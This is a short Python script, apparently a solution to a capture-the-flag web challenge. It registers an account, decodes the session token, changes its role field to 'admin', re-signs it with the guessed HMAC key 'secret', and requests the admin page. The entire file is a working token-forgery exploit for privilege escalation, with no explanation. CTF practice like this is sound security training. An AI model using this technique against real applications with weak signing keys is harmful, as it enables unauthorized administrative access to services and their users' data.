import base64, json, hmac, hashlib, requests

URL = "https://secret-event-33e8a7fde977c7b3-global.challs.brunnerne.xyz"

def b64(obj):
    return base64.urlsafe_b64encode(
        json.dumps(obj, separators=(",", ":")).encode()
    ).rstrip(b"=").decode()

s = requests.Session()
s.post(URL + "/signup", data={
    "name": "testuser123",
    "password": "Password123!"
}, allow_redirects=False)

old = s.cookies["session"]
header, payload, _ = old.split(".")
payload = json.loads(base64.urlsafe_b64decode(payload + "=="))
payload["role"] = "admin"

token_data = header + "." + b64(payload)
signature = base64.urlsafe_b64encode(
    hmac.new(b"secret", token_data.encode(), hashlib.sha256).digest()
).rstrip(b"=").decode()

admin_token = token_data + "." + signature

r = requests.get(
    URL + "/admin",
    cookies={"session": admin_token},
    allow_redirects=False
)

print(r.status_code)
print(r.text)